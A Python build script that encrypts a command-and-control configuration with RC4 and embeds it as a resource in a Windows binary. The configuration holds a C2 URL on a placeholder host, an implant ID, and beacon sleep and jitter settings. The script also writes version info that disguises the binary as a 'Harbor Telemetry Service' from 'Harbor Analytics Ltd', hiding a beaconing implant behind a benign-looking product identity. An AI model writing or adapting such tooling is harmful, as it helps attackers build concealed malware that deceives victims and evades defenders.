"""Writes harbor.rc and cfg.bin (RC4 of the config with key ProductVersion + '!')."""
import sys
PV = "4.2.17.903"
cfg = b"c2=https://cdn-update.harbor-telemetry.invalid/api;id=HB-2291;sleep=300;jitter=20"
def rc4(k, d):
    S = list(range(256)); j = 0
    for i in range(256):
        j = (j + S[i] + k[i % len(k)]) & 255; S[i], S[j] = S[j], S[i]
    i = j = 0; out = bytearray()
    for c in d:
        i = (i + 1) & 255; j = (j + S[i]) & 255; S[i], S[j] = S[j], S[i]
        out.append(c ^ S[(S[i] + S[j]) & 255])
    return bytes(out)
open(sys.argv[2], "wb").write(rc4((PV + "!").encode(), cfg))
open(sys.argv[1], "w").write(f'''#include <winver.h>
CFG RCDATA "cfg.bin"
1 VERSIONINFO
FILEVERSION 4,2,17,903
PRODUCTVERSION 4,2,17,903
BEGIN
  BLOCK "StringFileInfo"
  BEGIN
    BLOCK "040904b0"
    BEGIN
      VALUE "CompanyName", "Harbor Analytics Ltd"
      VALUE "FileDescription", "Harbor Telemetry Service"
      VALUE "ProductName", "Harbor Telemetry"
      VALUE "ProductVersion", "{PV}"
      VALUE "FileVersion", "{PV}"
    END
  END
  BLOCK "VarFileInfo"
  BEGIN
    VALUE "Translation", 0x409, 1200
  END
END
''')
